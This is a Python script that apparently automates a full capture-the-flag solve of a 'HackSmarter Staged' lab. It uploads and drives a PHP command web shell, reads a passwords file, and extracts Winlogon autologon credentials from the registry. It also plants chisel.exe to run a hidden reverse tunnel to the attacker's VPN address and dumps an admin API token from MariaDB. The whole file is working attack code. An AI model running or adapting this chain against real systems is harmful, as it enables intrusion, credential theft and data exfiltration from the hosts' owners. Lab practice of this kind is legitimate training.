#!/usr/bin/env python3
"""
boot2root.py - HackSmarter "Staged" end-to-end solve.

Chain
  1. Recon: web shell, tun0, web root, XAMPP passwords.txt   -> out/step1_recon.txt
  2. Winlogon DefaultUserName / DefaultPassword               -> out/step2_creds.txt
  3. Upload + launch chisel, reverse tunnel :13306            -> out/step3_tunnel.txt
  4. Read hacksmarter_db.final_config.admin_api_token         -> out/step4_flag.txt

Idempotent: a stage whose output file already exists and is non-empty is skipped,
so re-running after a partial solve never redoes completed work.

Requirements
  - Kali with curl, unzip, python3 and pymysql (`pip install pymysql`)
  - VPN up (tun0) and /etc/hosts entries for web.hacksmarter / sqlsrv.hacksmarter
  - chisel.exe is downloaded automatically if it is not already present locally

Usage
  python3 boot2root.py
"""
import os
import re
import socket
import subprocess
import sys
import time
import urllib.parse
import urllib.request

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
OUT_DIR = os.path.join(BASE_DIR, "out")

WEB_HOST = "web.hacksmarter"
SHELL_URL = "http://web.hacksmarter/hacksmarter/shell.php"
UPLOAD_URL = "http://web.hacksmarter/hacksmarter/upload.php"
UPLOADED_SHELL_URL = "http://web.hacksmarter/hacksmarter/uploads/shell.php"
WIN_UPLOAD_DIR = r"C:\xampp\htdocs\hacksmarter\uploads"
WIN_CHISEL = WIN_UPLOAD_DIR + r"\chisel.exe"

CHISEL_VERSION = "1.10.1"
CHISEL_ZIP_URL = (
    "https://github.com/jpillora/chisel/releases/download/"
    "v{0}/chisel_{0}_windows_amd64.zip".format(CHISEL_VERSION)
)

SHELL_SOURCE = "<?php system($_GET['cmd']); ?>"


# --------------------------------------------------------------------------- #
# helpers
# --------------------------------------------------------------------------- #
def out_path(name):
    return os.path.join(OUT_DIR, name)


def stage_done(name):
    p = out_path(name)
    return os.path.isfile(p) and os.path.getsize(p) > 0


def write_out(name, text):
    os.makedirs(OUT_DIR, exist_ok=True)
    with open(out_path(name), "w") as f:
        f.write(text)


def run(cmd, timeout=30, env=None):
    return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout, env=env)


def get_tun0_ip():
    rc, out, _ = run(["ip", "-4", "addr", "show", "tun0"])
    m = re.search(r"inet\s+(\d+\.\d+\.\d+\.\d+)/", out)
    if rc != 0 or not m:
        raise RuntimeError("Could not determine tun0 IPv4; is the VPN up?")
    return m.group(1)


def web_cmd(cmd, url=SHELL_URL, timeout=30):
    """Drive the PHP web shell; --data-urlencode handles spaces/quotes/backslashes."""
    try:
        r = run(["curl", "-sG", url, "--data-urlencode", "cmd=" + cmd],
                timeout=timeout)
        if r.returncode == 0 and r.stdout:
            return r.stdout
    except subprocess.TimeoutExpired:
        pass
    # urllib fallback
    try:
        u = url + "?cmd=" + urllib.parse.quote(cmd, safe="")
        with urllib.request.urlopen(u, timeout=timeout) as resp:
            return resp.read().decode(errors="replace")
    except Exception as exc:  # noqa: BLE001
        return "ERROR: " + str(exc)


def port_open(host, port, timeout=2):
    s = socket.socket()
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        return True
    except OSError:
        return False
    finally:
        s.close()


def parse_creds():
    txt = open(out_path("step2_creds.txt")).read()
    user = re.search(r"DefaultUserName\s*:\s*(\S+)", txt).group(1)
    pw = re.search(r"DefaultPassword\s*:\s*(\S+)", txt).group(1)
    return user, pw


# --------------------------------------------------------------------------- #
# stage 1 - recon
# --------------------------------------------------------------------------- #
def ensure_shell():
    """If the lab-provided shell is gone, upload our own to uploads/ and use it."""
    global SHELL_URL
    probe = web_cmd("whoami", timeout=15).strip()
    if "j.smith" in probe or "ec2amaz" in probe.lower():
        return
    print("    provided shell not responding; uploading a fresh one via upload.php")
    tmp = "/tmp/opencode/shell.php"
    os.makedirs("/tmp/opencode", exist_ok=True)
    with open(tmp, "w") as f:
        f.write(SHELL_SOURCE)
    r = run(["curl", "-s", "-m", "60", "-F", "fileToUpload=@" + tmp, UPLOAD_URL], timeout=90)
    if "successfully uploaded" not in r.stdout:
        raise RuntimeError("Could not upload a fallback web shell: " + r.stdout[:200])
    SHELL_URL = UPLOADED_SHELL_URL
    probe = web_cmd("whoami", timeout=15).strip()
    if "j.smith" not in probe and "ec2amaz" not in probe.lower():
        raise RuntimeError("Web shell still not responding: " + probe[:200])


def stage1():
    if stage_done("step1_recon.txt"):
        print("[*] Stage 1 already complete - skipping")
        return
    print("[*] Stage 1: reconnaissance")
    ensure_shell()

    hosts = ""
    if os.path.isfile("/etc/hosts"):
        with open("/etc/hosts") as f:
            hosts = "\n".join(l.strip() for l in f if "hacksmarter" in l)

    tun0 = run(["ip", "-4", "addr", "show", "tun0"])[1].strip()
    whoami = web_cmd("whoami").strip()
    webroot = web_cmd(r"dir C:\xampp\htdocs\hacksmarter")
    uploads = web_cmd(r"dir " + WIN_UPLOAD_DIR)
    passwords = web_cmd(r"type C:\xampp\passwords.txt")

    write_out(
        "step1_recon.txt",
        "Stage 1 - Reconnaissance\n"
        "==================================================\n\n"
        "Web shell: " + SHELL_URL + "\n\n"
        "/etc/hosts relevant entries:\n" + hosts + "\n\n"
        "tun0 IPv4:\n" + tun0 + "\n\n"
        "Web shell whoami:\n" + whoami + "\n\n"
        "Web root dir:\n" + webroot + "\n\n"
        "Uploads dir:\n" + uploads + "\n\n"
        "passwords.txt:\n" + passwords + "\n",
    )
    print("    saved out/step1_recon.txt")


# --------------------------------------------------------------------------- #
# stage 2 - Winlogon credentials
# --------------------------------------------------------------------------- #
def stage2():
    if stage_done("step2_creds.txt"):
        print("[*] Stage 2 already complete - skipping")
        return
    print("[*] Stage 2: extracting Winlogon credentials")

    ps = (
        "powershell -NoP -Command \"Get-ItemProperty "
        "'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon' "
        "| Select-Object DefaultUserName,DefaultPassword | Format-List\""
    )
    out = web_cmd(ps)
    user = re.search(r"DefaultUserName\s*:\s*(\S+)", out)
    pw = re.search(r"DefaultPassword\s*:\s*(\S+)", out)
    if not user or not pw:
        out = web_cmd(r'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"')
        user = re.search(r"DefaultUserName\s+REG_SZ\s+(\S+)", out)
        pw = re.search(r"DefaultPassword\s+REG_SZ\s+(\S+)", out)
    if not user or not pw:
        raise RuntimeError("Failed to extract Winlogon credentials: " + out[:300])

    write_out(
        "step2_creds.txt",
        "Stage 2 - Winlogon Credential Extraction\n"
        "==================================================\n"
        "Source: HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\n"
        "Method: PowerShell Get-ItemProperty via web shell\n\n"
        "DefaultUserName : {0}\n"
        "DefaultPassword : {1}\n".format(user.group(1), pw.group(1)),
    )
    print("    saved out/step2_creds.txt")


# --------------------------------------------------------------------------- #
# stage 3 - chisel reverse tunnel
# --------------------------------------------------------------------------- #
def find_local_chisel():
    for c in (
        os.path.join(BASE_DIR, "chisel.exe"),
        "/home/kali/Documents/Hacksmarter/New_Hire/chisel.exe",
        "/home/kali/Downloads/chisel.exe",
        "/tmp/opencode/chisel.exe",
    ):
        if os.path.isfile(c):
            return c
    return None


def download_chisel():
    print("    downloading chisel.exe (v%s)" % CHISEL_VERSION)
    os.makedirs("/tmp/opencode", exist_ok=True)
    zip_path = "/tmp/opencode/chisel_win.zip"
    r = run(["curl", "-sL", "-o", zip_path, CHISEL_ZIP_URL], timeout=180)
    if r.returncode != 0 or not os.path.isfile(zip_path):
        raise RuntimeError("Failed to download chisel: " + CHISEL_ZIP_URL)
    import zipfile

    with zipfile.ZipFile(zip_path) as z:
        z.extract("chisel.exe", "/tmp/opencode")
    return "/tmp/opencode/chisel.exe"


def ensure_chisel_uploaded():
    listing = web_cmd(r"dir " + WIN_UPLOAD_DIR)
    if "chisel.exe" in listing:
        print("    chisel.exe already on target")
        return
    local = find_local_chisel() or download_chisel()
    print("    uploading %s" % local)
    r = run(
        ["curl", "-s", "-m", "180", "-F", "fileToUpload=@" + local, UPLOAD_URL],
        timeout=200,
    )
    if "successfully uploaded" not in r.stdout:
        raise RuntimeError("Upload failed: " + r.stdout[:300])
    if "chisel.exe" not in web_cmd(r"dir " + WIN_UPLOAD_DIR):
        raise RuntimeError("chisel.exe not visible in uploads after upload")


def start_chisel_server():
    if port_open("127.0.0.1", 8080):
        print("    chisel server already listening on 8080")
        return
    print("    starting chisel server on 8080")
    log = open("/tmp/opencode/chisel_server.log", "w")
    subprocess.Popen(
        ["chisel", "server", "-p", "8080", "--reverse"],
        stdout=log, stderr=subprocess.STDOUT,
        stdin=subprocess.DEVNULL, start_new_session=True,
    )
    for _ in range(20):
        time.sleep(0.5)
        if port_open("127.0.0.1", 8080):
            return
    raise RuntimeError("chisel server did not start on 8080")


def launch_client(lhost):
    ps = (
        "powershell -NoP -Command \"Start-Process '" + WIN_CHISEL + "' "
        "-ArgumentList 'client','" + lhost + ":8080','R:13306:sqlsrv.hacksmarter:3306' "
        "-RedirectStandardOutput '" + WIN_UPLOAD_DIR + r"\cout.log' "
        "-RedirectStandardError '" + WIN_UPLOAD_DIR + r"\cerr.log' "
        "-WindowStyle Hidden\""
    )
    # The web shell may block on the spawned process; that is expected.
    web_cmd(ps, timeout=12)


def stage3():
    if stage_done("step3_tunnel.txt"):
        print("[*] Stage 3 already complete - skipping")
        return
    print("[*] Stage 3: uploading chisel.exe and building the reverse tunnel")
    lhost = get_tun0_ip()
    ensure_chisel_uploaded()
    start_chisel_server()

    if not port_open("127.0.0.1", 13306):
        launch_client(lhost)

    deadline = time.time() + 90
    while time.time() < deadline and not port_open("127.0.0.1", 13306):
        time.sleep(2)
    if not port_open("127.0.0.1", 13306):
        cerr = web_cmd(r"type " + WIN_UPLOAD_DIR + r"\cerr.log")
        raise RuntimeError("Tunnel not listening on 13306. Client log:\n" + cerr[:600])

    cerr = web_cmd(r"type " + WIN_UPLOAD_DIR + r"\cerr.log").strip()
    write_out(
        "step3_tunnel.txt",
        "Stage 3 - Reverse Tunnel via Chisel\n"
        "==================================================\n\n"
        "1. chisel.exe delivered through upload.php (field fileToUpload) to:\n"
        "   " + WIN_CHISEL + "\n\n"
        "2. Kali chisel server:\n"
        "   chisel server -p 8080 --reverse\n\n"
        "3. Windows client started in place (hidden, logs redirected):\n"
        "   Start-Process '" + WIN_CHISEL + "' -ArgumentList "
        "'client','" + lhost + ":8080','R:13306:sqlsrv.hacksmarter:3306'\n\n"
        "4. Client log (" + WIN_UPLOAD_DIR + r"\cerr.log" + "):\n"
        + (cerr if cerr else "(not captured)") + "\n\n"
        "5. Listener verification:\n"
        "   127.0.0.1:13306 -> sqlsrv.hacksmarter:3306 (TCP connect OK)\n",
    )
    print("    saved out/step3_tunnel.txt")


# --------------------------------------------------------------------------- #
# stage 4 - MariaDB
# --------------------------------------------------------------------------- #
def stage4():
    if stage_done("step4_flag.txt") and "FLAG{" in open(out_path("step4_flag.txt")).read():
        print("[*] Stage 4 already complete - skipping")
        return
    print("[*] Stage 4: reading hacksmarter_db.final_config over the tunnel")
    user, pw = parse_creds()

    import pymysql

    conn = pymysql.connect(
        host="127.0.0.1", port=13306, user=user, password=pw,
        database="hacksmarter_db", connect_timeout=15, read_timeout=15,
    )
    try:
        with conn.cursor() as cur:
            cur.execute("SELECT id, key_name, key_value FROM final_config;")
            rows = cur.fetchall()
    finally:
        conn.close()

    token = None
    lines = ["id\tkey_name\tkey_value"]
    for row in rows:
        lines.append("\t".join(str(x) for x in row))
        if row[1] == "admin_api_token":
            token = row[2]
    if not token:
        raise RuntimeError("admin_api_token not found in final_config")

    write_out(
        "step4_flag.txt",
        "Stage 4 - MariaDB / MySQL Extraction\n"
        "==================================================\n"
        "Target: hacksmarter_db.final_config (127.0.0.1:13306 -> sqlsrv.hacksmarter:3306)\n"
        "Credentials: {0} / {1}\n\n"
        "Query:\nSELECT * FROM hacksmarter_db.final_config;\n\n"
        "Output:\n{2}\n\n"
        "Extracted admin_api_token:\n{3}\n".format(user, pw, "\n".join(lines), token),
    )
    print("    saved out/step4_flag.txt")
    print("[+] FLAG:", token)


# --------------------------------------------------------------------------- #
def main():
    os.makedirs(OUT_DIR, exist_ok=True)
    try:
        stage1()
        stage2()
        stage3()
        stage4()
    except subprocess.TimeoutExpired as exc:
        print("[!] Command timed out:", exc)
        sys.exit(1)

    txt = open(out_path("step4_flag.txt")).read()
    m = re.search(r"FLAG\{[^}]+\}", txt)
    print("[+] Done. admin_api_token =", m.group(0) if m else "<not found>")


if __name__ == "__main__":
    main()
